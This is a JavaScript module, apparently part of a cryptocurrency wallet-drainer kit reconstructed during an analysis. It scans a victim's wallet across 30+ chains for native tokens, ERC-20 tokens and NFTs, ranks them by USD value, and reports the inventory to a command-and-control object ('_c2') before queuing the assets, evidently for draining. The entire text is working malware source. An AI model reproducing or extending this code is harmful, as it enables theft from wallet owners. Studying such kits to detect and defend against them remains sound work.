/**
 * MODULE: Multi-Chain Fan — Parallel RPC balance calls across 30+ chains
 * CONFIRMED — Evidence: File 06 (Multi-Chain Asset Discovery), file 16.
 */
const _multiChainFan = (function() {
  const CHAINS = "__CHAIN_CONFIGS__";

  async function scanAll(walletAddress) {
    _stateMachine.transition(_stateMachine.STATES.SCANNING);

    const scanPromises = CHAINS.map(chain =>
      _scanChain(chain, walletAddress).catch(() => ({ chain: chain.name, assets: [] }))
    );

    const results = await Promise.allSettled(scanPromises);
    const allAssets = [];

    for (const result of results) {
      if (result.status === "fulfilled" && result.value.assets.length > 0) {
        allAssets.push(...result.value.assets);
      }
    }

    const sorted = _assetSorter.sortByValue(allAssets);

    await _c2.reportAssets({
      wallet_address: walletAddress,
      total_assets: sorted.length,
      total_value_usd: sorted.reduce((sum, a) => sum + (a.usd_value || 0), 0),
      assets: sorted
    });

    _stateMachine.setAssetQueue(sorted);
    return sorted;
  }

  async function _scanChain(chain, walletAddress) {
    const provider = new ethers.JsonRpcProvider(chain.rpc);
    const assets = [];

    const nativeBalance = await provider.getBalance(walletAddress);
    if (nativeBalance > 0n) {
      assets.push({
        type: "native",
        chain: chain.name,
        chain_id: chain.chainId,
        symbol: chain.nativeSymbol,
        balance: nativeBalance.toString(),
        decimals: 18,
        usd_value: 0
      });
    }

    const erc20Assets = await _erc20Scanner.scan(provider, walletAddress, chain);
    assets.push(...erc20Assets);

    const nftAssets = await _nftScanner.scan(provider, walletAddress, chain);
    assets.push(...nftAssets);

    return { chain: chain.name, assets };
  }

  return { scanAll };
})();
